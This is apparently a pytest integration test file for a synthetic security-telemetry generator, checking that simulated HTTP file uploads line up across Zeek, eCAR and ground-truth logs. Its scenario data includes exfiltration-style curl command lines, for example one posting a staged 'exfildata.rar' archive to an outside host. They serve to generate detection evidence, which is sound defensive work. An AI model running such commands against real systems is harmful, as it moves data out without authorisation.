# Copyright (c) 2026 Cisco Systems, Inc. and its affiliates
# SPDX-License-Identifier: MIT

"""End-to-end coverage for authored cleartext HTTP request file analysis."""

import json
from datetime import UTC, datetime
from pathlib import Path

import pytest

from evidenceforge.generation.activity.http_multipart import build_http_multipart_context
from evidenceforge.generation.engine import GenerationEngine
from evidenceforge.models.http import HttpMultipartEntitySpec
from evidenceforge.models.scenario import (
    BaselineActivity,
    Environment,
    EventSpacingConfig,
    NetworkConfig,
    NetworkSegment,
    NetworkSensor,
    OutputSpec,
    ProxyConfig,
    Scenario,
    StorylineEvent,
    System,
    TimeWindow,
    User,
)
from tests.integration.test_ground_truth_reconciliation import _scenario


@pytest.mark.parametrize("event_type", ["connection", "beacon"])
def test_command_created_archive_supplies_multipart_size(tmp_path: Path, event_type: str) -> None:
    archive = r"C:\Temp\board-review.zip"
    scenario = _scenario(
        tmp_path,
        [
            {
                "type": "process",
                "process_name": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "command_line": f'powershell.exe -Command "Compress-Archive -Path C:\\Reviews -DestinationPath {archive} -Force"',
            }
        ],
        formats=["ecar", "zeek"],
    )
    scenario.time_window.duration = "3m"
    upload: dict = {
        "type": event_type,
        "dst_ip": "198.51.100.92",
        "dst_port": 80,
        "hostname": "upload.workspace-sync.example",
        "service": "http",
        "method": "POST",
        "uri": "/api/objects",
        "status_code": 201,
        "request_multipart": {
            "parts": [
                {
                    "name": "file",
                    "local_source_path": archive,
                    "filename": "board-review.zip",
                    "content_type": "application/zip",
                }
            ]
        },
    }
    if event_type == "beacon":
        upload.update(interval="5s", count=1)
    scenario.storyline.append(
        StorylineEvent(
            id="upload-archive",
            time="+90s",
            actor="alice",
            system="WS01",
            activity="Upload the archive created by the earlier command",
            events=[
                {
                    "type": "process",
                    "process_name": r"C:\Windows\System32\curl.exe",
                    "command_line": f'curl.exe -F "file=@{archive};type=application/zip" http://upload.workspace-sync.example/api/objects',
                },
                upload,
            ],
        )
    )
    GenerationEngine(scenario, tmp_path).generate()
    http_row = next(
        row
        for row in _read_ndjson(tmp_path, "http.json")
        if row.get("host") == "upload.workspace-sync.example" and row["request_body_len"] > 0
    )
    file_row = next(
        row for row in _read_ndjson(tmp_path, "files.json") if row["fuid"] in http_row["orig_fuids"]
    )
    assert 0 < file_row["seen_bytes"] < http_row["request_body_len"]
    if event_type == "connection":
        truth = json.loads((tmp_path / "GROUND_TRUTH.json").read_text())
        multipart = next(
            event["attributes"]["http_multipart"]["request"]
            for event in truth["events"]
            if event.get("attributes", {}).get("http_multipart")
        )
        assert http_row["request_body_len"] == multipart["body_len"]
        assert file_row["seen_bytes"] == multipart["parts"][0]["decoded_size"]
    endpoint_files = [
        row
        for row in _read_ndjson(tmp_path, "ecar.json")
        if row.get("object") == "FILE" and row.get("properties", {}).get("file_path") == archive
    ]
    assert {row["action"] for row in endpoint_files} >= {"CREATE", "READ"}


def _read_ndjson(root: Path, filename: str) -> list[dict]:
    return [
        json.loads(line)
        for path in root.rglob(filename)
        for line in path.read_text(encoding="utf-8").splitlines()
        if line
    ]


@pytest.mark.parametrize("explicit_proxy", [False, True])
def test_delayed_multipart_upload_keeps_its_foreground_client(
    tmp_path: Path, explicit_proxy: bool
) -> None:
    """A typed multipart request retains its exact client through the response."""
    host = "diagnostics.workspace-sync.example"
    archive = "/tmp/support-diagnostics.tar.gz"
    proxy_option = "--proxy http://10.0.20.10:8080 " if explicit_proxy else ""
    command = f"curl {proxy_option}--form 'report=@{archive}' http://{host}/api/reports"
    scenario = _scenario(
        tmp_path,
        [
            {"type": "process", "process_name": "/usr/bin/curl", "command_line": command},
            {
                "type": "connection",
                "hostname": host,
                "dst_ip": "93.184.216.34",
                "dst_port": 80,
                "service": "http",
                "uri": "/api/reports",
                "method": "POST",
                "status_code": 201,
                "response_body_len": 96,
                "request_multipart": {
                    "parts": [
                        {
                            "name": "report",
                            "local_source_path": archive,
                            "filename": Path(archive).name,
                            "body_len": 1572864,
                        }
                    ]
                },
            },
        ],
        formats=["ecar", "zeek"],
    )
    scenario.environment.systems[0].os = "Ubuntu 24.04"
    # Establish the foreground session before launching the delayed upload.
    scenario.time_window.duration = "6m"
    scenario.storyline[0].event_spacing = EventSpacingConfig(
        mode="explicit_offsets", offsets=["0s", "32s"]
    )
    scenario.storyline.insert(
        0,
        StorylineEvent(
            id="local-session",
            time="+5s",
            actor="alice",
            system="WS01",
            activity="Open the local session for the upload",
            events=[{"type": "logon", "logon_type": 2}],
        ),
    )
    if explicit_proxy:
        scenario.environment.proxy = ProxyConfig(mode="explicit")
        scenario.environment.systems.append(
            System(
                hostname="PROXY",
                ip="10.0.20.10",
                os="Ubuntu 24.04",
                type="server",
                roles=["forward_proxy"],
            )
        )
        scenario.environment.network.segments.append(
            NetworkSegment(
                name="proxy", cidr="10.0.20.0/24", exposure="internal", systems=["PROXY"]
            )
        )
    GenerationEngine(scenario, tmp_path).generate()

    http = next(
        row
        for row in _read_ndjson(tmp_path, "http.json")
        if row.get("host") == host and row.get("method") == "POST"
    )
    response = next(
        row for row in _read_ndjson(tmp_path, "files.json") if row["fuid"] in http["resp_fuids"]
    )
    connection = next(
        row for row in _read_ndjson(tmp_path, "conn.json") if row["uid"] == http["uid"]
    )
    endpoint = _read_ndjson(tmp_path, "ecar.json")
    launch = next(
        row
        for row in endpoint
        if row["object"] == "PROCESS"
        and row["action"] == "CREATE"
        and archive in row["properties"].get("command_line", "")
    )
    exit_event = next(
        row
        for row in endpoint
        if row["objectID"] == launch["objectID"] and row["action"] == "TERMINATE"
    )
    flow = next(
        row
        for row in endpoint
        if row["object"] == "FLOW"
        and row["hostname"] == launch["hostname"]
        and row["properties"].get("src_port") == str(http["id.orig_p"])
        and row["properties"].get("dst_ip") == http["id.resp_h"]
        and row["properties"].get("dst_port") == str(http["id.resp_p"])
    )
    assert flow.get("actorID") == launch["objectID"]
    assert (response["ts"] + response["duration"]) * 1000 < exit_event["timestamp_ms"]
    assert (connection["ts"] + connection["duration"]) * 1000 < exit_event["timestamp_ms"]


@pytest.mark.soak
def test_curl_raw_42_mib_rar_upload_correlates_http_files_endpoint_and_ground_truth(
    tmp_path: Path,
) -> None:
    """The canonical scenario example produces exact request-side evidence end to end."""

    scenario = Scenario(
        version="1.0",
        name="http-upload-acceptance",
        description="Focused cleartext HTTP upload acceptance scenario",
        environment=Environment(
            description="One workstation with Zeek visibility",
            users=[
                User(
                    username="analyst",
                    full_name="Test Analyst",
                    email="analyst@corp.local",
                    primary_system="hostA",
                )
            ],
            systems=[
                System(
                    hostname="hostA",
                    ip="10.0.0.10",
                    os="Windows 11",
                    type="workstation",
                    assigned_user="analyst",
                )
            ],
            network=NetworkConfig(
                segments=[
                    NetworkSegment(
                        name="workstations",
                        cidr="10.0.0.0/24",
                        exposure="internal",
                        systems=["hostA"],
                    )
                ],
                sensors=[
                    NetworkSensor(
                        type="network",
                        name="core-zeek",
                        monitoring_segments=["workstations"],
                        direction="bidirectional",
                        placement="span",
                        capture_profile="well_synced",
                        log_formats=["zeek"],
                    )
                ],
            ),
        ),
        time_window=TimeWindow(
            start=datetime(2024, 1, 15, 10, 0, tzinfo=UTC),
            duration="1h",
        ),
        baseline_activity=BaselineActivity(
            description="Minimal background activity",
            intensity="low",
            variation="low",
        ),
        storyline=[
            StorylineEvent(
                id="upload-001",
                time="+15m",
                actor="analyst",
                system="hostA",
                activity="Upload a staged RAR file over cleartext HTTP",
                events=[
                    {
                        "type": "process",
                        "process_name": r"C:\Windows\System32\curl.exe",
                        "command_line": (
                            r"C:\Windows\System32\curl.exe --data-binary "
                            r"@C:\Temp\exfildata.rar "
                            "http://some.site/uploads/accept-upload"
                        ),
                    },
                    {
                        "type": "connection",
                        "dst_ip": "45.33.32.30",
                        "dst_port": 80,
                        "hostname": "some.site",
                        "service": "http",
                        "method": "POST",
                        "uri": "/uploads/accept-upload",
                        "request_body_len": 42 * 1024 * 1024,
                        "status_code": 200,
                    },
                ],
            )
        ],
        output=OutputSpec(
            logs=[{"format": "zeek"}, {"format": "ecar"}, {"format": "windows"}],
            destination="./data",
        ),
    )

    GenerationEngine(scenario, tmp_path).generate()

    http_row = next(
        row for row in _read_ndjson(tmp_path, "http.json") if row["request_body_len"] == 44_040_192
    )
    assert "orig_filenames" not in http_row
    assert http_row["orig_mime_types"] == ["application/vnd.rar"]
    upload_row = next(
        row for row in _read_ndjson(tmp_path, "files.json") if row["fuid"] in http_row["orig_fuids"]
    )
    assert upload_row["conn_uids"] == [http_row["uid"]]
    assert upload_row["is_orig"] is True
    assert upload_row["tx_hosts"] == [http_row["id.orig_h"]]
    assert upload_row["rx_hosts"] == [http_row["id.resp_h"]]
    assert upload_row["total_bytes"] == upload_row["seen_bytes"] == 44_040_192
    assert upload_row["mime_type"] == "application/vnd.rar"
    assert upload_row["sha1"]

    conn_row = next(
        row for row in _read_ndjson(tmp_path, "conn.json") if row["uid"] == http_row["uid"]
    )
    assert conn_row["ts"] <= upload_row["ts"]
    assert upload_row["ts"] + upload_row["duration"] <= (
        conn_row["ts"] + conn_row["duration"] + 0.000001
    )

    ecar_rows = _read_ndjson(tmp_path, "ecar.json")
    curl_create = next(
        row
        for row in ecar_rows
        if row.get("object") == "PROCESS"
        and row.get("action") == "CREATE"
        and str(row.get("properties", {}).get("image_path", "")).endswith("curl.exe")
    )
    local_read = next(
        row
        for row in ecar_rows
        if row.get("object") == "FILE"
        and row.get("action") == "READ"
        and row.get("properties", {}).get("file_path") == r"C:\Temp\exfildata.rar"
    )
    assert local_read["pid"] == curl_create["pid"]

    ground_truth = json.loads((tmp_path / "GROUND_TRUTH.json").read_text(encoding="utf-8"))
    upload_truth = next(
        event["attributes"]["http_upload"]
        for event in ground_truth["events"]
        if event.get("attributes", {}).get("http_upload")
    )
    assert upload_truth | {"wire_filename": upload_truth.get("wire_filename")} == {
        "request_body_len": 44_040_192,
        "mime_type": "application/vnd.rar",
        "local_source_path": r"C:\Temp\exfildata.rar",
        "local_source_filename": "exfildata.rar",
        "wire_filename": None,
    }


@pytest.mark.slow
def test_curl_multipart_42_mib_rar_upload_uses_leaf_and_envelope_sizes(
    tmp_path: Path,
) -> None:
    """A multipart RAR upload separates the decoded file from serialized body bytes."""

    multipart_spec = HttpMultipartEntitySpec.model_validate(
        {
            "media_type": "multipart/form-data",
            "boundary": "------------------------0123456789ABCDEF",
            "parts": [
                {
                    "name": "archive",
                    "body_len": 42 * 1024 * 1024,
                    "local_source_path": r"C:\Temp\exfildata.rar",
                    "filename": "exfildata.rar",
                    "content_type": "application/vnd.rar",
                    "detected_mime_type": "application/vnd.rar",
                }
            ],
        }
    )
    multipart = build_http_multipart_context(multipart_spec, stable_key="acceptance")
    scenario = Scenario(
        version="1.0",
        name="http-multipart-upload-acceptance",
        description="Focused cleartext HTTP multipart upload acceptance scenario",
        environment=Environment(
            description="One workstation with Zeek visibility",
            users=[
                User(
                    username="analyst",
                    full_name="Test Analyst",
                    email="analyst@corp.local",
                    primary_system="hostA",
                )
            ],
            systems=[
                System(
                    hostname="hostA",
                    ip="10.0.0.10",
                    os="Windows 11",
                    type="workstation",
                    assigned_user="analyst",
                )
            ],
            network=NetworkConfig(
                segments=[
                    NetworkSegment(
                        name="workstations",
                        cidr="10.0.0.0/24",
                        exposure="internal",
                        systems=["hostA"],
                    )
                ],
                sensors=[
                    NetworkSensor(
                        type="network",
                        name="core-zeek",
                        monitoring_segments=["workstations"],
                        direction="bidirectional",
                        placement="span",
                        capture_profile="well_synced",
                        log_formats=["zeek"],
                    )
                ],
            ),
        ),
        time_window=TimeWindow(
            start=datetime(2024, 1, 15, 10, 0, tzinfo=UTC),
            duration="1h",
        ),
        baseline_activity=BaselineActivity(
            description="Minimal background activity",
            intensity="low",
            variation="low",
        ),
        storyline=[
            StorylineEvent(
                id="multipart-upload-001",
                time="+15m",
                actor="analyst",
                system="hostA",
                activity="Upload a RAR file in a cleartext HTTP form",
                events=[
                    {
                        "type": "process",
                        "process_name": r"C:\Windows\System32\curl.exe",
                        "command_line": (
                            r"C:\Windows\System32\curl.exe "
                            r"-F archive=@C:\Temp\exfildata.rar "
                            "http://some.site/uploads/accept-upload"
                        ),
                    },
                    {
                        "type": "connection",
                        "dst_ip": "45.33.32.30",
                        "dst_port": 80,
                        "hostname": "some.site",
                        "service": "http",
                        "method": "POST",
                        "uri": "/uploads/accept-upload",
                        "request_body_len": multipart.body_len,
                        "request_multipart": multipart_spec.model_dump(mode="json"),
                        "status_code": 200,
                    },
                ],
            )
        ],
        output=OutputSpec(
            logs=[{"format": "zeek"}, {"format": "ecar"}, {"format": "windows"}],
            destination="./data",
        ),
    )

    GenerationEngine(scenario, tmp_path).generate()

    http_row = next(
        row
        for row in _read_ndjson(tmp_path, "http.json")
        if row["request_body_len"] == multipart.body_len
    )
    assert http_row["request_body_len"] > 44_040_192
    assert http_row["orig_filenames"] == ["exfildata.rar"]
    assert http_row["orig_mime_types"] == ["application/vnd.rar"]
    upload_row = next(
        row for row in _read_ndjson(tmp_path, "files.json") if row["fuid"] in http_row["orig_fuids"]
    )
    assert upload_row["seen_bytes"] == 44_040_192
    assert "total_bytes" not in upload_row
    assert upload_row["is_orig"] is True
    assert upload_row["filename"] == "exfildata.rar"
    assert upload_row["mime_type"] == "application/vnd.rar"

    local_reads = [
        row
        for row in _read_ndjson(tmp_path, "ecar.json")
        if row.get("object") == "FILE"
        and row.get("action") == "READ"
        and row.get("properties", {}).get("file_path") == r"C:\Temp\exfildata.rar"
    ]
    assert len(local_reads) == 1

    ground_truth = json.loads((tmp_path / "GROUND_TRUTH.json").read_text(encoding="utf-8"))
    multipart_truth = next(
        event["attributes"]["http_multipart"]
        for event in ground_truth["events"]
        if event.get("attributes", {}).get("http_multipart")
    )
    assert multipart_truth["request"]["body_len"] == multipart.body_len
    assert multipart_truth["request"]["parts"][0]["decoded_size"] == 44_040_192
    assert multipart_truth["request"]["parts"][0]["fuids"]
